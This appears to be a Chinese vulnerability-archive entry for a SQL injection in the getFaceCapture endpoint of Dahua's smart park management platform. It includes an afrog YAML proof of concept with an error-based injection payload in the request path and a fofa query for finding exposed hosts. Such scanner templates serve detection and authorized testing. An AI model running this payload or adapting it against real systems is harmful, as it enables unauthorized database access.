---
title: 'dahua-zhyq-getfacecapture-sqli: 大华 智慧园区综合管理平台 getFaceCapture SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华 智慧园区综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhyq-getfacecapture-sqli.yaml
biupoc_url: https://poc.biu.life/ti/pIhqT2NhSNIWzUTR5onulSSjNJUSjb_w3WK3QT1LSZmfga8DsqBcNwLT3lAH49QviFm49rv-x-SNpJSCs3YkLHp6c2KaLlZ6QnNkNlqvdCDHIkTSCk9U6b7m5DG15HqkwmQzjCvbxuK4e4OmD8q_eWslBy4Jyo7r9P4D
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E5%A4%A7%E5%8D%8E%20%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20getFaceCapture%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%20%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20getFaceCapture%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.13/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0getFaceCapture_SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.py
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0pageJson%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17663954.html
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20searchJson%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/e18acba5-e9e9-4e21-b9c8-36d5fd70853d
---

# dahua-zhyq-getfacecapture-sqli: 大华 智慧园区综合管理平台 getFaceCapture SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pIhqT2NhSNIWzUTR5onulSSjNJUSjb_w3WK3QT1LSZmfga8DsqBcNwLT3lAH49QviFm49rv-x-SNpJSCs3YkLHp6c2KaLlZ6QnNkNlqvdCDHIkTSCk9U6b7m5DG15HqkwmQzjCvbxuK4e4OmD8q_eWslBy4Jyo7r9P4D) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华 智慧园区综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华 智慧园区综合管理平台 getFaceCapture 接口存在SQL注入漏洞，攻击者通过漏洞可以执行任意SQL语句，获取数据库敏感信息fofa: app="dahua-智慧园区综合管理平台"

## PoC

```yaml
id: dahua-zhyq-getfacecapture-sqli

info:
  name: 大华 智慧园区综合管理平台 getFaceCapture SQL注入漏洞
  author: peiqi
  severity: high
  verified: true
  description: |-
    大华 智慧园区综合管理平台 getFaceCapture 接口存在SQL注入漏洞，攻击者通过漏洞可以执行任意SQL语句，获取数据库敏感信息
    fofa: app="dahua-智慧园区综合管理平台"
  reference:
    - https://peiqi.wgpsec.org/wiki/iot/大华/大华%20智慧园区综合管理平台%20getFaceCapture%20SQL注入漏洞.html
  tags: dahua,sqli
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /portal/services/carQuery/getFaceCapture/searchJson/%7B%7D/pageJson/%7B%22orderBy%22:%221%20and%201=updatexml(1,concat(0x7e,(select%20md5(123123)),0x7e),1)--%22%7D/extend/%7B%7D
    expression: response.status == 500 && response.body.bcontains(b'4297f44b13955235245b2497399d7a9')
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-zhyq-getfacecapture-sqli-大华-智慧园区综合管理平台-getfacecapture-sql注入漏洞.yaml`](../../pocs/2025/2025_dahua-zhyq-getfacecapture-sqli-大华-智慧园区综合管理平台-getfacecapture-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhyq-getfacecapture-sqli.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E5%A4%A7%E5%8D%8E%20%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20getFaceCapture%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%20%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20getFaceCapture%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.13/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0getFaceCapture_SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.py
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0pageJson%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17663954.html
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20searchJson%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/e18acba5-e9e9-4e21-b9c8-36d5fd70853d
